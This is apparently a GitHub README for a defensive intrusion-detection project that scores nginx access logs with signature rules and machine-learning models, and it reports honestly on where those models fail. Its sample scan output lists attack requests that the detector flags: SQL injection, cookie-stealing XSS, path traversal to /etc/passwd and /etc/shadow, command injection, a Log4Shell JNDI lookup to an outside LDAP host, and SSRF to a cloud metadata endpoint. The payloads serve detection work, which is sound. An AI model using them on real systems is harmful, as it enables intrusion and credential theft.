<div align="center">

<img src=".github/banner.svg" width="100%" alt="AI Web Threat Detection: signature and behavioural detection over nginx access logs" />

<a href="https://github.com/Niranjan20061907/ai-threat-detection/actions/workflows/ci.yml"><img src="https://github.com/Niranjan20061907/ai-threat-detection/actions/workflows/ci.yml/badge.svg" alt="CI" /></a>
<img src="https://img.shields.io/badge/python-3.12+-0D1219?style=flat-square&logo=python&logoColor=00FF9C&labelColor=080B10" alt="Python 3.12+" />
<img src="https://img.shields.io/badge/tests-546_passing-0D1219?style=flat-square&logo=pytest&logoColor=00FF9C&labelColor=080B10" alt="546 tests passing" />
<img src="https://img.shields.io/badge/database-PostgreSQL-0D1219?style=flat-square&logo=postgresql&logoColor=00D9FF&labelColor=080B10" alt="PostgreSQL" />
<img src="https://img.shields.io/badge/status-step_16_done-0D1219?style=flat-square&labelColor=080B10" alt="Status: step 16 done" />

[Build log](docs/README.md) · [Roadmap](docs/ROADMAP.md) · [Architecture](#architecture) · [Progress](#progress) · [Try it](#try-it) · [Design highlights](#design-highlights-so-far) · [Layout](#layout)

</div>

## Overview

A real-time threat detection engine that reads nginx access logs and decides, request by request, whether the traffic is an attack. It combines **signature rules**, which work from day 0, with an **ML ensemble** (autoencoder, random forest and isolation forest) that will learn what normal traffic looks like.

I'm building it **step by step** to learn how ML-based intrusion detection works end to end: log parsing, feature engineering, anomaly detection, async pipelines and real-time alerting.

> **Status:** it runs end to end. nginx's log goes in; attacks come out as incidents on a dashboard, live, where a person marks them as real or false. Rules find the attacks and three trained models add to the verdict. On traffic from my own simulator the numbers are nearly perfect. **On data I didn't generate they don't hold** ([Step 11](docs/11-outside-data.md)), so on a new site the models may raise an alert but never create one. Next: learning from the reviews (see the [roadmap](docs/ROADMAP.md)).
>
> **How and why each step was built:** see the [build log](docs/README.md), one page per step.

## Architecture

```mermaid
flowchart LR
    LOG["nginx access.log"] --> PARSE["Parser"]
    PARSE --> REQ["Per-request features<br/>29 per request"]
    PARSE --> IPW["Per-IP behaviour<br/>sliding windows, kept in Redis"]
    REQ --> RULES["Rule engine<br/>signatures + behaviour"]
    IPW --> RULES
    REQ --> ENC["Encoder<br/>61-number vector<br/>+ schema fingerprint"]
    IPW --> ENC
    SIM["Training data<br/>simulated sessions,<br/>replayed through the pipeline"] -.-> ML
    ENC --> ML["ML ensemble (ONNX)<br/>autoencoder + random forest<br/>+ isolation forest"]
    RULES --> FUSE["Score fusion<br/>LOW / MEDIUM / HIGH"]
    ML --> FUSE
    FUSE --> DB[("PostgreSQL<br/>alerts, incidents,<br/>log position, reviews")]
    DB -- "LISTEN / NOTIFY" --> API["API<br/>FastAPI + WebSocket"] <--> UI["Dashboard<br/>review queue"]

    classDef done fill:#0B2A1F,stroke:#00FF9C,color:#E6EDF3
    class LOG,PARSE,REQ,IPW,RULES,ENC,SIM,ML,FUSE,DB,API,UI done
```
<sub>Interactive map of the code: [GitDiagram](https://gitdiagram.com/Niranjan20061907/ai-threat-detection)</sub>

## Progress

| Step | What | Status |
|---|---|---|
| 0 | Project setup + hand-labelled sample log (34 lines) | ✅ |
| 1 | nginx log parser (never crashes on hostile input) | ✅ |
| 2 | Rule engine: SQLi, XSS, traversal, command injection, Log4Shell, SSRF, CRLF, open redirect, scanners | ✅ |
| 3 | Per-request features: 29 measurements per request (entropy, encoding depth, structure, client) | ✅ |
| 4 | Per-IP behaviour: 13 sliding-window features in Redis + behaviour rules (brute force, error storms, floods) | ✅ |
| 5 | Feature encoding: 42 named features → 61 numbers (one-hot, sin/cos time, log scaling) with a layout fingerprint | ✅ |
| 6 | Training data: simulated sessions (people, APIs, crawlers, 8 attack types) replayed through the real pipeline; train/test use different payloads | ✅ |
| 7 | Train and evaluate: random forest, isolation forest, autoencoder; thresholds from validation, quality gate | ✅ |
| 8 | ONNX export + inference engine: parity-tested, checksummed, batch inference, rules-only fallback | ✅ |
| 9 | Hardening: CI, licence, input-length cap, trusted-proxy client IP, circularity experiment, more attack types | ✅ |
| 10 | Score fusion: one calibrated verdict per request, signature override, inputs chosen by cross-validation | ✅ |
| 11 | Evaluation on outside data: CSIC 2010 (request-only model), false alarms on real access logs, realistic attack rates | ✅ |
| 12 | [Write-up](docs/12-method.md): shortcut learning in intrusion detection and how to test for it, over ten seeds | ✅ |
| 13 | [Site calibration](docs/13-site-calibration.md): rate limits learned from the site's own traffic, models can't alert alone on a new site | ✅ |
| 14 | [Live pipeline](docs/14-live-pipeline.md): log tailer that survives rotation and crashes, bounded queues, batched scoring, incidents | ✅ |
| 15 | [Database, API and dashboard](docs/15-api-and-dashboard.md): alerts and log position in one transaction, live updates, reviews, locked dependencies | ✅ |
| 16 | [The whole system in one command](docs/16-docker-and-demo.md): Docker Compose with a real nginx, simulated attackers, tests on the running containers and in a browser | ✅ |
| next | Retraining from reviews, attacks spread over many addresses | |

Known shortcomings and the order they get fixed in: [docs/ROADMAP.md](docs/ROADMAP.md).

## Try it

With [Docker](https://docs.docker.com/get-started/get-docker/), everything at once: a demo shop behind nginx, the detector, Postgres, Redis and the dashboard. The first build trains the models and takes a few minutes.

```bash
docker compose up -d --build --wait
docker compose run --rm dashboard user admin     # choose a password
docker compose --profile demo up -d              # simulated visitors and attackers
```

Then open the [dashboard](http://localhost:8000), or attack the [shop](http://localhost:8080) yourself. `docker compose --profile demo down -v` removes it all again.

Without Docker, the detector and the training code:

```bash
cd backend
python3 -m venv .venv
.venv/bin/pip install -e . --group dev

.venv/bin/ruff check .                                           # lint (also run in CI)
.venv/bin/pytest -v                                              # 511 tests
.venv/bin/python -m app scan ../data/sample-logs/sample-access.log
.venv/bin/python -m app scan access.log --trusted-proxy 10.0.0.0/8     # behind a load balancer
.venv/bin/python -m app watch /var/log/nginx/access.log --state watch.json --alerts alerts.jsonl    # live
.venv/bin/python -m app features ../data/sample-logs/sample-access.log --line 15

# with a Postgres: the detector and the dashboard
export THREAT_DB_URL=postgresql://user@localhost/threats
.venv/bin/python -m app user admin                               # asks for a password
.venv/bin/python -m app watch /var/log/nginx/access.log          # stores alerts and its position
.venv/bin/python -m app serve                                    # http://127.0.0.1:8000

# training
.venv/bin/python -m ml.build_dataset                             # ~35 s → data/generated/
.venv/bin/python -m ml.train                                     # ~20 s → backend/models/
.venv/bin/python -m ml.fusion                                    # fit the verdict, choose its inputs
.venv/bin/python -m ml.export                                    # ONNX + parity check
.venv/bin/python -m ml.benchmark                                 # speed by batch size
.venv/bin/python -m ml.ablation                                  # do the models copy the rules?
.venv/bin/python -m app features ../data/sample-logs/sample-access.log --line 15 --models models
```

Output of `scan` on the bundled sample log:

```text
LINE  SEV    SCORE  RULES                                              IP              REQUEST
  11  HIGH    0.85  SQL_INJECTION                                      192.0.2.77      GET /products?id=1'%20OR%201=1--
  12  HIGH    0.85  SQL_INJECTION                                      192.0.2.77      GET /products?id=-1%20UNION%20SELECT%20username,password%20FROM%20u...
  13  HIGH    0.80  XSS                                                192.0.2.77      GET /search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E
  14  MEDIUM  0.60  PATH_TRAVERSAL                                     192.0.2.77      GET /download?file=../../../../etc/passwd
  15  HIGH    0.70  PATH_TRAVERSAL,DOUBLE_ENCODING,HIGH_ERROR_RATE     192.0.2.77      GET /download?file=%252e%252e%252f%252e%252e%252fetc%252fshadow
  16  HIGH    0.95  COMMAND_INJECTION,PATH_TRAVERSAL                   192.0.2.77      GET /tools/ping?host=127.0.0.1;cat%20/etc/passwd
  17  HIGH    0.95  LOG4SHELL                                          198.51.100.66   GET /
  18  HIGH    0.95  LOG4SHELL                                          198.51.100.66   GET /?x=$%7Bjndi:ldap://198.51.100.66:1389/a%7D
  19  HIGH    0.70  SSRF                                               192.0.2.77      GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security...
  20  MEDIUM  0.65  CRLF_INJECTION                                     192.0.2.77      GET /redirect?url=/home%0d%0aSet-Cookie:%20session=attacker
  21  MEDIUM  0.55  OPEN_REDIRECT                                      192.0.2.77      GET /redirect?next=//evil.example.net/login
  22  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /.env
  23  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /.git/config
  24  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /wp-admin/
  25  LOW     0.35  SCANNER_UA                                         45.33.32.156    GET /phpmyadmin/
  26  LOW     0.40  SCANNER_UA,HIGH_ERROR_RATE                         45.33.32.156    GET /admin.php
  29  MEDIUM  0.60  BRUTE_FORCE                                        192.0.2.140     POST /login
  30  MEDIUM  0.60  BRUTE_FORCE                                        192.0.2.140     POST /login
  31  HIGH    0.90  LOGIN_AFTER_FAILURES,BRUTE_FORCE,HIGH_ERROR_RATE   192.0.2.140     POST /login

34 lines | 32 parsed | 2 malformed | flagged: HIGH 9, MEDIUM 5, LOW 5
```

On the labelled sample: every attack is caught with zero false positives on normal traffic. Brute force is caught from the third failed login, and the successful login that follows is HIGH. The first two failures can't be flagged in real time: at that point they look exactly like a user mistyping a password.

## Model results (Step 10)

Test set: 76,643 requests from separate simulations, with attack payloads never seen in training. Thresholds are chosen on validation data; the test set is only used for this report.

| | Precision | Recall | PR-AUC | False alarms | Stealth attackers¹ | Attacks the rules miss² |
|---|---|---|---|---|---|---|
| Rules (Steps 2–4) | 0.998 | 0.942 | 0.955 | 0.06% | 70.6% | — |
| Random forest | 0.999 | 1.000 | 1.000 | 0.04% | 99.0% | 99.7% |
| Autoencoder | 0.979 | 0.987 | 0.999 | 0.70% | 56.5% | 91.2% |
| Isolation forest | 0.981 | 0.789 | 0.981 | 0.51% | 0.7% | 51.1% |
| **Fused verdict** (rules + forest, signature override) | 0.999 | 1.000 | 1.000 | 0.02% | 99.8% | 99.6% |

¹ Payloads from attackers who otherwise browse like a normal user. ² 1,114 test attacks (SQL comments, HTML entities, IPs written in decimal, `https:host` redirects...) that no rule flags.

These numbers come from **synthetic** traffic and are optimistic: the simulator and the detector were written by the same person.

## On data I didn't generate (Step 11)

| | Simulated test set | CSIC 2010 (labelled, access-log view) | Real shop log, 10.4M requests (unlabelled) |
|---|---|---|---|
| Rules | 0.06% false alarms | 0.00% false alarms, 11.8% recall | 10.1% of requests flagged, 93% by one rate rule |
| Supervised forest / fused verdict | 0.02% false alarms (fused) | **28% false alarms, 3–70% over ten seeds** (forest) | 1.5% flagged, ~33,000 alerts or ~10,600 incidents a day |
| Autoencoder | 0.70% false alarms | 0.61% false alarms, best PR-AUC (trained on CSIC's own normal traffic) | 52% flagged → 0.79% once recalibrated on the site |

The forest learned facts about my simulated site (script files only came from scanners, most POSTs were brute force), not attacks. Changing only the file type, or only the method, of a normal request removes most of those false alarms. Signature rules stay precise and quiet; the behaviour thresholds and anomaly models only work once fitted to the site they watch. Full numbers, method and caveats: [docs/11-outside-data.md](docs/11-outside-data.md).

## Calibrated to the site (Step 13)

Learned on the first half of that real log, measured on the second, per day:

| | Default: alerts / incidents | With a site profile: alerts / incidents |
|---|---|---|
| Rules | 196,090 / 2,648 | 11,689 / 444 |
| Fused verdict | 32,260 / 10,221 | 7,547 / **295** |

It isn't free: on simulated attacks, the profile lowers the fused verdict's recall from 99.96% to 94.2% and stealth detection from 99.8% to 70.7%, because models may no longer alert alone on a site they weren't trained on. Why I chose that: [docs/13-site-calibration.md](docs/13-site-calibration.md).

## Dashboard

![Incidents arriving and being reviewed while simulated attackers visit the demo shop](docs/images/demo.gif)

<sub>Simulated traffic.</sub>

## Design highlights so far

- **Tested by killing it.** In CI, the running detector is killed in the middle of 2,731 requests and nginx rotates its log. The database then holds exactly the 964 alerts that one undisturbed pass over the log finds.
- **Measuring Redis changed the design.** Fetching an IP's history for every request limited a flood from one address to 29 requests a second. The detector now reads from memory and keeps Redis as the copy that survives a restart: 360 on the same machine.
- **One IPv6 user counts as one client.** Limits and incidents use the /64 network, so changing address for every request no longer avoids them.
- **Nothing lost, nothing repeated.** With a database, alerts and the log position are saved in one transaction, so after a crash the detector continues exactly where the database is.
- **The dashboard assumes its data is hostile.** It shows text written by attackers to someone who is logged in, so the page only ever creates text nodes, a test forbids `innerHTML`, and a strict content security policy backs that up.
- **Reviews measure the rules.** Marking incidents as real or false counts, for each rule, how often it was right on real traffic.
- **One service less.** Postgres `LISTEN`/`NOTIFY` replaces Redis pub/sub for live updates, and only announces an alert once it's stored.
- **A crash repeats lines, it never skips them.** The live pipeline saves its position only after an alert is written. A test kills the real process in the middle of 6,000 attacks and checks that none is lost.
- **Overload waits on disk.** Queues are bounded, so when scoring falls behind, the reader stops and the backlog stays in the log file. About 4,500 requests a second with models on a laptop; alerts come out within about 0.3 seconds of the line being written.
- **An attacker can't hide behind their own flood as easily.** A flood from one IP slowed detection for everyone. Making the window maths 2.7 times faster, with bit-identical training data, reduced that; [what's left](docs/14-live-pipeline.md#limitations) is documented.
- **Limits come from a budget, not a guess.** Nobody knows their site's normal request rate, but anyone can say how many incidents a day they can handle. Rate limits are the lowest that fit that budget on past traffic. Set at 10 a day, they raised 9.4 and 7.7 on traffic they had never seen.

- **Caught shortcut learning with a targeted probe.** The first random forest scored F1 0.999 on unseen payloads, which was too good. Its top features were session behaviour (error rate, referer), so I tested attackers who browse normally and slip in one payload every few pages. Over ten seeds, forests trained without such attackers catch **1.2%** of those payloads and forests trained with them **98.8%**, while both score **the same 0.999** on an ordinary test set. Stealth recall is now part of the quality gate, so a retrain can't regress silently.
- **No number is chosen on the test set.** Validation is split off by whole session (rows from one session share window features, so a row-level split leaks). The forest's threshold maximises validation F1; the autoencoder's and isolation forest's are the 99.5th percentile of normal validation traffic, accepting ~0.5% false alarms by design. The robust scaler (median/IQR) is fitted on training rows only.
- **A quality gate, and a record of every run.** Training exits non-zero unless the forest reaches F1 ≥ 0.80, PR-AUC ≥ 0.85 and stealth recall ≥ 0.80 on the test set; every run appends its parameters and metrics to `runs.jsonl`, and artefacts carry the feature-layout fingerprint.

- **Production runs models without the training stack.** The three models are exported to ONNX and run with onnxruntime (85 MB) instead of PyTorch (634 MB) and scikit-learn. Parity tests show the exported scores match the originals to within 0.000001, and a test runs the engine in a Python process where PyTorch and scikit-learn can't even be imported.
- **A model problem can't take detection down.** Missing runtime, missing or tampered files (SHA-256 checksums), a stale feature layout, or models that failed the quality gate: the engine refuses to load, says why, and the service keeps detecting with rules alone.
- **Batching, measured.** Scoring one request per call costs 1.1 ms (about 900 requests per second); batches of 50 cost 42 µs per request, 26× cheaper.
- **Measured where it breaks, on data I didn't generate.** On CSIC 2010 the simulator-trained forest flags 3–70% of normal requests depending on the seed; I traced it to the file type and the method (facts about my simulated site, not about attacks) by changing one at a time and scoring again. On 10.4 million real requests, the rules would raise ~222,000 alerts a day, almost all from one rate threshold. Both results are reported next to the simulated ones instead of being tuned away.
- **Checked against data the simulator didn't write.** On the hand-labelled sample, the random forest catches all 21 attacks with 1 false alarm (a browser's automatic `/favicon.ico` 404, behaviour my simulated browsers lack). The autoencoder flags 5 of 11 normal requests, against 0.70% on simulated traffic. That's distribution shift, documented as the main open problem, and I don't tune the simulator to pass this check set.
- **Each model has to earn its place in the verdict.** Which scores the fused verdict combines was decided by session-grouped cross-validation on validation data, with the rule fixed in advance (the smallest set within 2% of the best log loss). Neither the autoencoder nor the isolation forest earned a place on simulated data, so the verdict is rules + forest; on CSIC 2010, though, the autoencoder was the best model. A confirmed critical signature can never be lowered by the models.
- **Proved the models don't just copy the rules.** Three inputs are the rules' own answers. Retrained without them, the forest caught *more* of the attacks the rules miss on ten of ten seeds (median 99.6% vs 94.3%) and was more stable, so it no longer reads them; the autoencoder got worse, so it keeps them.
- **Hostile input has a fixed cost.** Fields are capped at 8 KB (nginx's default): a 4 MB log line went from ~800 ms to 5 ms. A cut request is flagged MEDIUM, because padding past an inspection limit is a known way to hide a payload.
- **X-Forwarded-For is only believed from trusted proxies**, read right to left, so a client can't pick its own IP, and users behind one load balancer are no longer merged into one "brute-force attacker".
- **A threshold never sits on a score.** Two scripts disagreed about the same model: 8,000 identical requests scored exactly at the threshold, and rounding in the last bit flipped them between runs. Thresholds now lie halfway between two scores.
- **Tests first.** A hand-labelled log (`data/sample-logs/labels.csv`) is the ground truth every detector is scored against.
- **The parser never raises.** Logs contain attacker-controlled bytes, so bad lines return `None` instead of crashing a 24/7 pipeline.
- **Measured before optimising.** A split-based "fast path" was benchmarked at only ~10% faster than the regex (`strptime` takes ~90% of parse time), so it was removed.
- **Decode before matching.** Repeated URL-decoding defeats double-encoding evasion (`%252e%252e%252f` → `../`).
- **Rules are data.** Each rule declares its regex, severity score and which fields it searches (Log4Shell is checked in the User-Agent and Referer too).
- **Score = max + small boost.** Several weak signals can't outrank one critical one.
- **False-positive tests for every rule.** `rock and roll`, `o'reilly`, `;jsessionid`, curl and Googlebot must stay clean.
- **Features are a typed, frozen dataclass**, not a loose dict. A typo in a feature name is an error, and the field order defines the model's input order.
- **Decode depth as a feature.** How many layers of URL encoding a request uses (`%252e` = 2) is a strong evasion signal; normal traffic is almost always 0.
- **Behaviour in Redis sorted sets.** One sorted set per IP (score = timestamp) makes every sliding window a single range query; five commands run in one atomic round trip, keys expire when an IP goes quiet, and history per IP is capped so a flood can't exhaust memory.
- **Storage behind an interface.** The same contract tests run against every store, so the CLI needs no server and the service survives a restart with its history.
- **Minimum sample sizes for ratios.** One 404 is a 100% error rate; behaviour rules only judge a ratio after enough requests.
- **The encoder is a contract.** Models read positions, not names, so every feature is either encoded or excluded with a written reason (a test enforces it), and a SHA-256 fingerprint of the layout will stop a model from running on a vector it wasn't trained on.
- **Encodings that don't lie to the model.** Categories are one-hot with an `other` bucket (GET=1, POST=2 would invent an order), file extensions are grouped by risk, hour and weekday are sin/cos so 23:00 sits next to 00:00, and attacker-controlled sizes and counts are log-scaled. Learned scaling waits for training so test data can't leak into it.
- **Training data from behaviour, not from vectors.** The generator simulates sessions (a person reading pages, an app polling an API, a crawler, a health check, scanners, brute force, injection attempts) and writes real log lines. Those are replayed through the production parser, features, window aggregator and encoder, so training features can't drift from live ones and the per-IP behaviour columns hold real values.
- **A test set that measures generalisation.** Train and test use disjoint attack payloads and separate simulations, and the test pool includes evasions the rules miss (SQL comments, HTML entities, the metadata IP written as `2852039166`). Hard negatives (quotes in searches, random tracking tokens, shared office IPs, insiders on internal IPs) stop the models learning shortcuts.
- **Precise definitions over library shortcuts.** Python's `is_private` treats documentation ranges like `192.0.2.0/24` as private, and `splitext('/.env')` returns no extension. Both would hide real signals, so both are defined explicitly and tested.

## Layout

```
backend/
  app/
    core/ingestion/parsers.py    nginx combined / main format parser, field caps
    core/ingestion/client_ip.py  real client IP behind trusted proxies
    core/ingestion/tailer.py     follow a live log through rotation and restarts
    core/features/patterns.py    attack regexes + URL decoding
    core/features/signatures.py  scanner and crawler User-Agents
    core/features/extractor.py   29 per-request features
    core/features/stats.py       Shannon entropy
    core/features/window.py      per-IP sliding-window features
    core/features/path_class.py  page, asset or automatic icon request
    core/features/event_store.py history stores: memory, Redis, both
    core/features/aggregator.py  ties store + window maths together
    core/features/encoder.py     features -> 61-number model input
    core/detection/rules.py      signature + behaviour rules
    core/detection/severity.py   LOW / MEDIUM / HIGH
    core/detection/inference.py  ONNX inference engine, rules-only fallback
    core/detection/fusion.py     one verdict per request, signature override
    core/detection/site_profile.py  what's learned from one site's traffic
    core/detection/incidents.py  group alerts into incidents
    pipeline.py                  the live pipeline: read, analyse, score, emit
    storage/                     Postgres: migrations, alerts, users, queries
    web/server.py                the API: login, incidents, reviews
    web/live.py                  live updates from Postgres to every browser
    web/static/                  the dashboard: plain HTML, CSS and JavaScript
    __main__.py                  CLI: scan, features, watch, serve, user, prune
  ml/
    payloads.py                  attack payloads, split train / test
    traffic.py                   session simulator -> labelled access logs
    build_dataset.py             replays logs -> X.npy, y.npy, meta.json
    data.py                      load a split, session-grouped validation split
    scaling.py                   robust scaler (median / IQR), JSON-serialisable
    forests.py                   random forest + isolation forest
    autoencoder.py               PyTorch autoencoder, early stopping
    metrics.py                   precision, recall, F1, PR-AUC, thresholds
    train.py                     train, evaluate, quality gate, save artefacts
    export.py                    ONNX export, checksummed manifest, parity check
    benchmark.py                 inference speed by batch size
    ablation.py                  retrain without the rules' own answers
    fusion.py                    choose and fit the fused verdict
    probe.py                     stealth probe and rule-column ablation, 10 seeds
    csic.py                      evaluation on CSIC 2010
    transfer.py                  what breaks the transfer to CSIC, 10 seeds
    reallogs.py                  alert volume on a real access log
    calibrate.py                 learn a site profile, measure it on the rest
    replay.py                    send simulated visitors to a real web server
    live_benchmark.py            speed and alert delay of the live pipeline
  tests/
  uv.lock                        exact version of every dependency
  Dockerfile                     trains the models, then a small image without the training code
compose.yml                      nginx, detector, dashboard, Postgres, Redis, demo traffic
deploy/                          nginx configuration and the demo shop's page
e2e/                             tests on the running containers and in a browser
.github/workflows/ci.yml         lint + tests on Python 3.12 and 3.14, and the whole stack
data/sample-logs/                hand-labelled sample traffic
docs/                            build log: what was built in each step, and why
```

---

<div align="center"><sub><code>01 // SECURITY ENGINEERING</code> · part of <a href="https://github.com/Niranjan20061907">Niranjan K's portfolio</a></sub></div>
